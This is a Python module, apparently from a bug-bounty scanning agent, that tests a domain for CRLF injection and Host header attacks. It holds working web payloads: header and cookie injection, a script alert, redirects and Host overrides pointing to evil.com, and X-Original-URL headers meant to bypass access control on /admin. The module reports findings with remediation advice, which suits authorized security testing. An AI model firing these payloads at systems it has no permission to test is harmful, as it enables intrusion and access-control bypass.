"""
Bug Bounty Agent - Header Injection Testing
Tests for CRLF injection and Host header attacks.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)

CRLF_PAYLOADS = [
    "%0d%0aInjected-Header:mia_crlf_test",
    "%0d%0aSet-Cookie:mia_crlf=pwned",
    "%0d%0a%0d%0a<script>alert(1)</script>",
    "%0d%0aLocation:%20https://evil.com",
    "%E5%98%8A%E5%98%8DInjected-Header:mia_crlf_test",
    "%0AInjected-Header:mia_crlf_test",
]

HOST_PAYLOADS = [
    ("Host", "evil.com"),
    ("X-Forwarded-Host", "evil.com"),
    ("X-Forwarded-For", "127.0.0.1"),
    ("X-Host", "evil.com"),
    ("X-Original-URL", "/admin"),
    ("X-Rewrite-URL", "/admin"),
]


async def test_crlf_injection(domain: str) -> dict:
    """Test for CRLF injection."""
    results = {"domain": domain, "findings": [], "total_tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    sem = asyncio.Semaphore(MAX_CONCURRENT)
    test_paths = ["", "redirect?url=", "login?next=", "search?q="]

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for path in test_paths:
            found_for_path = False
            for payload in CRLF_PAYLOADS:
                if found_for_path:
                    break
                async with sem:
                    url = f"{base_url}/{path}{payload}"
                    try:
                        resp = await client.get(
                            url,
                            headers={"User-Agent": USER_AGENTS[0]},
                            follow_redirects=False,
                        )
                        results["total_tested"] += 1
                        resp_headers_str = str(dict(resp.headers)).lower()

                        if "injected-header" in resp_headers_str or "mia_crlf" in resp_headers_str:
                            results["findings"].append({
                                "type": "CRLF Injection",
                                "severity": "high",
                                "location": url,
                                "evidence": "Injected header appeared in response headers",
                                "payload": payload,
                                "remediation": "Sanitize CRLF characters from all user input before including in HTTP responses.",
                            })
                            found_for_path = True

                        elif "mia_crlf=pwned" in resp.headers.get("set-cookie", ""):
                            results["findings"].append({
                                "type": "CRLF Injection (Cookie)",
                                "severity": "high",
                                "location": url,
                                "evidence": "Injected Set-Cookie header in response. Attacker can set arbitrary cookies.",
                                "payload": payload,
                                "remediation": "Sanitize CRLF characters from user input.",
                            })
                            found_for_path = True

                        elif "<script>alert(1)</script>" in resp.content.decode('utf-8', errors='replace') and "alert(1)" in payload:
                            results["findings"].append({
                                "type": "HTTP Response Splitting",
                                "severity": "critical",
                                "location": url,
                                "evidence": "CRLF injection leads to response body injection. Full XSS via response splitting.",
                                "payload": payload,
                                "remediation": "Sanitize CRLF characters. Critical vulnerability.",
                            })
                            found_for_path = True

                    except Exception:
                        pass

    return results


async def test_host_header(domain: str) -> dict:
    """Test for Host header injection."""
    results = {"domain": domain, "findings": [], "total_tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Get baseline
    baseline_body = ""
    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        try:
            resp = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
            baseline_body = resp.content.decode('utf-8', errors='replace')
        except Exception:
            pass

    test_urls = [base_url, f"{base_url}/forgot-password", f"{base_url}/reset-password", f"{base_url}/login"]
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for url in test_urls:
            for header_name, header_value in HOST_PAYLOADS:
                async with sem:
                    try:
                        headers = {"User-Agent": USER_AGENTS[0], header_name: header_value}
                        resp = await client.get(url, headers=headers, follow_redirects=False)
                        results["total_tested"] += 1

                        body = resp.content.decode('utf-8', errors='replace')
                        location = resp.headers.get("location", "")

                        # Host reflected in body (password reset poisoning)
                        if "evil.com" in body and "evil.com" not in baseline_body:
                            results["findings"].append({
                                "type": "Host Header Injection",
                                "severity": "high",
                                "location": url,
                                "evidence": f"Injected host 'evil.com' reflected in response body. Password reset poisoning possible.",
                                "payload": f"{header_name}: {header_value}",
                                "remediation": "Don't trust the Host header for generating URLs. Use a hardcoded server name.",
                            })
                            break

                        # Host reflected in redirect
                        if "evil.com" in location:
                            results["findings"].append({
                                "type": "Host Header Redirect",
                                "severity": "medium",
                                "location": url,
                                "evidence": f"Host header injection causes redirect to attacker domain. Location: {location}",
                                "payload": f"{header_name}: {header_value}",
                                "remediation": "Validate the Host header against a whitelist.",
                            })
                            break

                        # X-Original-URL bypass
                        if header_name in ("X-Original-URL", "X-Rewrite-URL") and resp.status_code == 200:
                            try:
                                admin_resp = await client.get(
                                    f"{base_url}/admin",
                                    headers={"User-Agent": USER_AGENTS[0]},
                                )
                                if admin_resp.status_code in (403, 401):
                                    results["findings"].append({
                                        "type": "Access Control Bypass via Header",
                                        "severity": "critical",
                                        "location": url,
                                        "evidence": f"{header_name}: /admin bypasses access control. Direct /admin returns {admin_resp.status_code}, header override returns 200.",
                                        "payload": f"{header_name}: {header_value}",
                                        "remediation": "Don't trust X-Original-URL or X-Rewrite-URL headers.",
                                    })
                                    break
                            except Exception:
                                pass

                    except Exception:
                        pass

    return results


async def scan_header_injection(domain: str) -> dict:
    """Run all header injection tests."""
    crlf_results = await test_crlf_injection(domain)
    host_results = await test_host_header(domain)

    all_findings = crlf_results["findings"] + host_results["findings"]

    return {
        "domain": domain,
        "total_tested": crlf_results["total_tested"] + host_results["total_tested"],
        "findings": all_findings,
        "total_findings": len(all_findings),
        "crlf_findings": len(crlf_results["findings"]),
        "host_findings": len(host_results["findings"]),
    }
